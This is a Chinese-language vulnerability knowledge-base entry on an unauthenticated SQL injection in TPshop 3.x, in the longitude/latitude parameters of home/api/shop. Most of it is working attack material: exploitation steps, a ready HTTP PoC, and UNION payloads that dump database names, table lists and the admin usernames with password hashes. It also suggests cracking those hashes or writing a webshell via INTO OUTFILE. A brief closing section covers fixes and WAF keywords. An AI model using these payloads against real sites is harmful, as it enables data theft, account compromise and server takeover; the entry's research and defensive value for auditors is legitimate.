---
id: web-generic-sqli-tpshop-home-api-shop-field-longitude-union
title: TPshop 前台 home/api/shop 的 longitude/latitude 拼进 ThinkPHP field() 表达式 SQL 注入：未授权 UNION 回显 user()/database()/tp_admin 密码哈希
type: scenario
domain: web
path: web/generic/sqli
technique: tpshop-home-api-shop-field-expression-sqli
tags:
- sqli
- php
- thinkphp
- tpshop
- field-clause
- union
- unauth
- ecommerce
- cms
- code-audit
- injection
cve: []
affected_versions: TPshop 3.X（原文标题标注“通杀3.X”）
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1325
  verified_at: '2026-12-16T15:37:51+08:00'
  notes: 已对照原文全文与 9 张图核对：Api.php shop() 源码（input longitude/s、latitude/s 拼 $field 交 field()->where()->order()->select()）、1064 报错截图、本地 29 列与示例站 28 列 UNION 回显 user()/version()/database()/tables/tp_admin 用户|哈希、PoC payload 与截图 post 数据一致；无 CVE；affected_versions 按原文标题“通杀3.X”设为 TPshop 3.X；dedup 对 top 候选（mobile/index2 where 拼接）为不同入口/sink，保留。
url: /docs/web/generic/sqli/web-generic-sqli-tpshop-home-api-shop-field-longitude-union/
draft: false
kb_aliases:
- TPshop 前台 API 注入
- home/api/shop 注入
- ThinkPHP field 表达式注入
- longitude 参数 SQL 注入
- latitude 参数 SQL 注入
- TPshop 3.X 通杀注入
---

## 一句话结论

TPshop 3.x（ThinkPHP 3）前台控制器 `application/home/controller/Api.php::shop()` 用 `input('longitude/s', 0)`、`input('latitude/s', 0)` 取字符串后，直接拼进 `$field = '*,round((SQRT((POW((('.$longitude.' - longitude)* 111),2))+ (POW((('.$latitude.' - latitude)* 111),2))),2) AS distance'`，再交给 `$shop->field($field)->where($where)->order($order)->select()`；ThinkPHP 的 `field()` 对字符串表达式不做参数绑定、原样拼进 SELECT 字段列表。未登录访问 `/index.php/home/api/shop`（`province_id`/`district_id` 非空绕过提前返回、`longitude` 非空进入拼接分支）即可在 `longitude` 中闭合表达式并注入 `UNION(SELECT ...)` 与 `#` 注释，用 28/29 列 UNION 直接把 `user()`、`version()`、`database()`、`information_schema` 表名和 `tp_admin` 用户名|密码哈希回显在 JSON 的 `shop_id`/`shop_name` 字段里。

## 原理

- **入口**：`application/home/controller/Api.php` 的 `public function shop()`（原文截图约 377–423 行）。取参：
  - `$province_id = input('province_id/d', 0); $city_id = input('city_id/d', 0); $district_id = input('district_id/d', 0);`（`/d` 强制数字）
  - `$shop_address = input('shop_address/s', ''); $longitude = input('longitude/s', 0); $latitude = input('latitude/s', 0);`（`/s` 按字符串处理，不做数值转换）
- **分流**：`if (empty($province_id) && empty($district_id)) { $this->ajaxReturn([]); }`——两者同时为空直接返回，所以 payload 里都要给非空值；随后 `$where = ['deleted' => 0, 'shop_status' => 1, 'province_id' => $province_id, 'city_id' => $city_id, 'district_id' => $district_id];`、`$field = '*'`、`$order = 'shop_id desc'`。
- **拼接点（sink）**：`if ($longitude) { $field = '*,round((SQRT((POW((('.$longitude.' - longitude)* 111),2))+ (POW((('.$latitude.' - latitude)* 111),2))),2) AS distance'; $order = 'distance ASC'; }`——`$longitude`、`$latitude` 原样进入 SQL 表达式（`if ($longitude)` 对任意非空字符串为真，如 `1'`）；`$shop_address` 非空时走数组条件 `$where['shop_name|shop_address'] = ['like', '%'.$shop_address.'%']`（该分支是参数绑定，不是本卡注入点）。
- **执行**：`$shop = new Shop(); $shop_list = $shop->field($field)->where($where)->order($order)->select();`
- **为什么成立**：ThinkPHP 的 `field()` 收到字符串时把它当作原始字段/表达式列表直接拼进 `SELECT <field> FROM ...`（字段列表无法用占位符参数化，`field()` 也不做转义）；`where()` 数组里的值则生成 PDO 命名占位符（`:where_deleted`、`:where_shop_status` 等）再绑定。于是最终 SQL 形如 `SELECT *,round((SQRT((POW(((1 - longitude)* 111),2))+ (POW(((1 - latitude)* 111),2))),2) AS distance FROM tp_shop WHERE deleted = :where_deleted AND ... ORDER BY distance ASC`，`longitude` 位置就是可注入的 SELECT 字段表达式。
- **验证注入**：`longitude=1'` 时页面抛出 `SQLSTATE[42000]: Syntax error or access violation: 1064 ... near '' - longitude)* 111),2))... AS distance FROM '' at line 1`（PDOException 原样回显报错和 SQL 片段）；原文还在第 399 行后插入 `Db::name('region')->getlastsql();` 观察生成的完整 SQL，确认 `$field` 未被预编译、直接带入执行。
- **UNION 构造要点**：
  - `$field` 位于 `SELECT ` 之后，payload 必须先把 `POW(((`、`SQRT(`、`round(` 的括号闭合，再自写 `AS distance FROM \`tp_shop\` WHERE ...`（把模板尾部 ` - longitude)* 111),2))+ ...` 与框架拼的 `FROM ... ORDER BY distance ASC` 用 `#` / `%23` 注释掉）；
  - 注入的 WHERE 片段要重复使用 ThinkPHP 生成的同一批命名占位符（`:where_deleted`、`:where_shop_status`、`:where_province_id`、`:where_city_id`、`:where_district_id`、`:where_shop_name`、`:where_shop_address`），这样 PDO 绑定参数与语句中的占位符匹配，才能正常执行；
  - UNION 两侧列数必须一致：原查询是 `*, round(...) AS distance`（表字段数 + 1 列）。原文提示“实战中需根据字段数调整一下Payload”，本地示例用 `(user()),(version()),(3)…(29)` 共 29 列，示例站标“字段数：28”，后续截图的 UNION 补齐到 28 列；
  - UNION 结果按第一段 SELECT 的列名（`shop_id, shop_name, user_id, user_name, ...`）序列化成 JSON，所以 `user()` 落在 `shop_id`、`version()`/`group_concat(...)` 落在 `shop_name`，后续列依次填 `"3"`、`"4"`…。

## 触发条件

- TPshop 3.x（ThinkPHP 3 架构）且 `/index.php/home/api/shop` 路由未登录可访问（前台 Api 控制器）；
- `province_id` 或 `district_id` 非空（`empty($province_id) && empty($district_id)` 为假），否则直接 `ajaxReturn([])`；
- `longitude` 非空（任意非空字符串均使 `if ($longitude)` 成立并进入 `$field` 拼接分支）；`latitude` 同样拼在同一表达式里，可作第二注入点；
- 目标库为 MySQL（报错 `1064`、`user()`/`information_schema` 可用）；页面/调试模式会回显 SQL 与异常便于精确拼 payload，但 UNION 结果本身经 JSON 接口返回，不依赖报错回显即可取数。

## 利用步骤

1. 访问 `/index.php/home/api/shop`：POST `province_id=1&city_id=2&district_id=1&shop_address=aaaa&latitude=1&longitude=1`，观察返回的 SQL/报错（插入 `getlastsql` 或触发 1064 报错）确认 `$field` 拼接位置与 WHERE 占位符清单；
2. 控 `longitude=1'` 触发 1064 语法错误，确认注入点在 `round((SQRT((POW(((` 之后；
3. 按目标字段数构造 UNION payload：闭合括号 → ` AS distance FROM \`tp_shop\` WHERE ...（重复框架占位符）` → `UNION(SELECT(...))` → `%23` 注释尾部；
4. 依次替换 UNION 第一列/第二列做数据回显（原文截图）：
   - 查权限：`UNION(SELECT(user()),(version()),(3),…, … )%23` → `shop_id`=`root@localhost`（本地示例）/`xxx@localhost`（示例站）、`shop_name`=`5.5.53`；
   - 查库名：`UNION(SELECT(database()),(2),(3),…)%23` → `shop_id` 返回库名（`pub_...`）；
   - 查表：`UNION(SELECT(database()),(group_concat(table_name)),(3),… FROM information_schema.tables WHERE table_schema='<库名>')%23` → `shop_name` 列出 `tp_account,tp_ad,tp_ad_position,tp_admin,tp_admin_role,tp_area_region,tp_article,tp_article2,tp_article_bak,tp_article_cat,tp_article_cat2,…` 等表；
   - 查管理员：`UNION(SELECT(database()),(group_concat(user_name,'|',password)),(3),… FROM tp_admin)%23` → `shop_name` 返回 `admin|86bd95…`、`e4_test|22…`、`tpshop|c6…` 等“用户名|密码哈希”拼接串；
5. 用拿到的管理员哈希离线爆破/撞库进入后台，或结合数据库 FILE 权限 `UNION SELECT ... INTO OUTFILE` 写 webshell（站库分离、secure_file_priv 限制时不可用）。

## PoC

```http
POST /index.php/home/api/shop HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

province_id=1&city_id=2&district_id=1&shop_address=aaaa&latitude=1&longitude=<PAYLOAD>
```

`<PAYLOAD>`（原文示例；UNION 占位 `(3)…(N)` 列数按目标 `tp_shop` 字段数 +1 调整）：

```text
1- latitude)* 111),2))),2) AS distance FROM `tp_shop` WHERE `deleted` = :where_deleted AND `shop_status` = :where_shop_status AND `province_id` = :where_province_id AND `city_id` = :where_city_id AND `district_id` = :where_district_id AND ( `shop_name` LIKE :where_shop_name OR `shop_address` LIKE :where_shop_address ) UNION(SELECT(user()),(version()),(3),(4),(5),(6),(7),(8),(9),(10),(11),(12),(13),(14),(15),(16),(17),(18),(19),(20),(21),(22),(23),(24),(25),(26),(27),(28),(29))%23
```

最简探测与取库名（截图复现版，示例站 28 列）：

```text
longitude=1'    → 触发 SQLSTATE[42000] 1064 语法错误，确认注入
longitude=1- latitude') 111),2)),2) AS distance FROM `tp_shop` WHERE `deleted` = :where_deleted AND `shop_status` = :where_shop_status AND `province_id` = :where_province_id AND `city_id` = :where_city_id AND `district_id` = :where_district_id AND ( `shop_name` LIKE :where_shop_name OR `shop_address` LIKE :where_shop_address ) UNION(SELECT(database()),(2),(3),(4),(5),(6),(7),(8),(9),(10),(11),(12),(13),(14),(15),(16),(17),(18),(19),(20),(21),(22),(23),(24),(25),(26),(27),(28))%23
```

返回示例（JSON 数组首项，列名沿用第一段 SELECT）：

```json
[{"shop_id":"root@localhost","shop_name":"5.5.53","user_id":"3","user_name":"4","shopper_name":"5","province_id":"6","city_id":"7","district_id":"8","shop_address":"9","longitude":"10.000000","latitude":"11.000000", "...":"..."}]
```

## 变体与关联

- 同源第二注入点：`latitude` 与 `longitude` 同被拼进 `$field` 表达式，二者可互换/同时使用。
- 列数适配：不同版本 `tp_shop` 表字段数不同（原文示例 28 字段 vs 本地 29 列），需数出 `SELECT *` 列数后调整 UNION 占位数量；无回显时可退回报错/布尔盲注。
- 框架级同类 sink：ThinkPHP 3.2.3 查询构造器关键字方法（`table/field/alias/join/union/group/having/comment/force`）参数直拼 SQL，见 [[web-generic-sqli-thinkphp32-query-builder-keyword-methods-injection]]；`order()` 数组键值拼接见 [[web-generic-sqli-thinkphp3-order-array-key-value-injection]]。
- 同产品其它已入库注入面：前台 `mobile/index/index2` where 字符串拼接（[[web-generic-sqli-tpshop-mobile-index2-id-where-concat]]）、供应商后台 `ajaxGoodsList` where 拼接（[[web-generic-sqli-tpshop-supplier-goods-ajax-where-concat]]）与排序注入（[[web-generic-sqli-tpshop-supplier-goods-ajax-orderby-concat]]）、`delGoodsImages` 删除型注入（[[web-generic-sqli-tpshop-supplier-delgoodsimages-filename-delete]]）。

## 检测与防御

- 修复：`longitude`/`latitude` 改用 `input('longitude/f')` 或在拼接前 `floatval()` 强转；根治是把 `round((SQRT(...)))` 表达式写死在代码里，坐标值以 PDO 参数绑定传入，绝不把请求参数拼进 `field()` 字符串；
- 关闭生产环境 `APP_DEBUG`/数据库报错回显，避免泄漏完整 SQL 模板与占位符清单（原文正靠 1064 报错和 `getlastsql()` 精确构造 payload）；
- WAF/审计监控 `home/api/shop` 等接口参数中的 `UNION`、`information_schema`、`user()`、`database()`、`group_concat`、`#`/`%23`；
- 数据库账号最小权限（禁用 FILE 权限、禁止跨库），管理员口令使用强哈希并加盐。
